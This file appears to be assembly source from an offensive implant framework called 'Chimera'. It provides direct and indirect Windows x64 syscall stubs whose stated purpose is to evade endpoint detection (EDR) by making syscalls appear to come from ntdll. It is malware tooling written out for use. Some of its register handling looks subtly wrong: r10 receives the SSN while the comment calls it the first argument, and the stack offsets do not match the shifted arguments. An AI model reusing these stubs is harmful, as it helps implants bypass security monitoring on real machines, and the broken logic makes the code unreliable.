; Chimera — Syscall stubs for x64
; Assembled by MASM (ml64.exe)
;
; Direct syscall  — SSN in eax, syscall executed from implant memory.
;   Risk: EDR stack origin checks flag syscall from non-ntdll address.
;
; Indirect syscall — SSN in eax, but JMP to a ntdll-hosted syscall gadget.
;   The syscall instruction then executes from ntdll's legitimate range.

.code

; -----------------------------------------------------------------
; ChimeraDirectSyscall(SSN, arg1, arg2, ...)
;   rcx = SSN, rdx..r9,stack = syscall args
;   Shuffle rcx->r10 per Windows x64 ABI, eax gets SSN from rcx
; -----------------------------------------------------------------
ChimeraDirectSyscall PROC
    mov    r10, rcx                ; ABI: first syscall arg into r10
    mov    eax, ecx                ; SSN is actually passed in ecx
    ; Shift real args down one slot: the caller passed SSN as arg0,
    ; so rdx..r9 contain the real syscall args 1..4.
    mov    rcx, rdx                ; arg1
    mov    rdx, r8                 ; arg2
    mov    r8,  r9                 ; arg3
    mov    r9,  [rsp + 28h]        ; arg4 from shadow store
    syscall
    ret
ChimeraDirectSyscall ENDP

; -----------------------------------------------------------------
; ChimeraIndirectSyscall(SSN, syscall_gadget_addr, arg1, arg2, ...)
;   rcx = SSN
;   rdx = pointer to a 'syscall; ret' gadget inside ntdll
;   r8..etc = real args
; -----------------------------------------------------------------
ChimeraIndirectSyscall PROC
    mov    r10, r8                 ; first real arg -> r10 (ABI)
    mov    eax, ecx                ; SSN -> eax
    mov    r11, rdx                ; stash gadget address
    mov    rcx, r8                 ; rcx = arg1
    mov    rdx, r9                 ; rdx = arg2
    mov    r8,  [rsp + 28h]        ; r8  = arg3
    mov    r9,  [rsp + 30h]        ; r9  = arg4
    jmp    r11                     ; jump into ntdll syscall gadget
ChimeraIndirectSyscall ENDP

END
